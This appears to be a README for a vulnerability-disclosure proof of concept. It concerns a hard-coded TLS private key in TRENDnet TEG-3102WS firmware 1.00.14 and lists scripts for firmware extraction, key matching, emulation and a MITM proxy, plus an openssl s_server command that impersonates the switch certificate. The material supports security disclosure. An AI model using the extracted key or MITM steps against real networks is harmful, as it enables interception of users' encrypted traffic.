# poc — B14-18 TRENDnet TEG-3102WS 1.00.14: hard-coded *.trendnet.com TLS private key

Run everything from the report directory (`cve_reports/TRENDnet/TEG-3102WS__B14-18`).
`FW` = `FW_TEG-3102WS_fw_v1.00.14.zip` (sha256 `b62b6971…0e154`). Only Python's standard library, `openssl`, `curl`
and `qemu-system-mips` / `qemu-mips` are needed. `_work/` is scratch and must be deleted afterwards.

| Script | Purpose |
| --- | --- |
| `unpack_fw.py` | zip → `.imag` (64 B header + tar) → `series_vmlinux.bix` (64 B header + LZMA) → gzip@`0x41A8E8` → newc CPIO → `rootfs/`, writes `init.cpio` (verbatim vendor archive) |
| `static_keycheck.py` | read-only proof: where `device.key`/`device.crt` sit in the image, certificate fields, modulus(key) == modulus(cert) |
| `qemu_user_keymatch.sh` | Level 2: the firmware's own `/bin/openssl` under `qemu-mips -L rootfs` (key ↔ certificate match) |
| `emu_tls_run.py` | Level 1: boots the switch once in `qemu-system-mips -M malta`, enables HTTPS with the vendor script, captures the served certificate, runs a MITM proxy loaded with the firmware key, quits the VM |
| `scan_key_reuse.py` | read-only scan of other firmware files for the same key (top-level ZIP members only) |

```sh
python3 -I poc/unpack_fw.py "$FW" --out _work/extract
python3 -I poc/static_keycheck.py "$FW" _work/extract
sh poc/qemu_user_keymatch.sh _work/extract/rootfs
python3 -I poc/emu_tls_run.py --fw-dir _work/extract/rootfs --cpio _work/extract/init.cpio --work _work/emu --out emulation_evidence/tls-<ts>
rm -rf _work
```

Attacker side (no device needed): any TLS server given the firmware's `device.crt` + `device.key` presents the switch's
certificate — tested with `openssl s_server -accept 127.0.0.1:<port> -cert rootfs/etc/ssl/certs/device.crt -key
rootfs/etc/ssl/certs/device.key -WWW`: a client sees `CN=*.trendnet.com`, SHA-256 `61:7F:B9:55…:62`
(`../emulation_evidence/tls-20261228T201832/attacker_s_server.txt`); `emu_tls_run.py` (class `Mitm`) shows the relay
form that also forwards the decrypted traffic to the switch.

Captured output of the run used in the report: `../emulation_evidence/tls-20261228T201832/`.
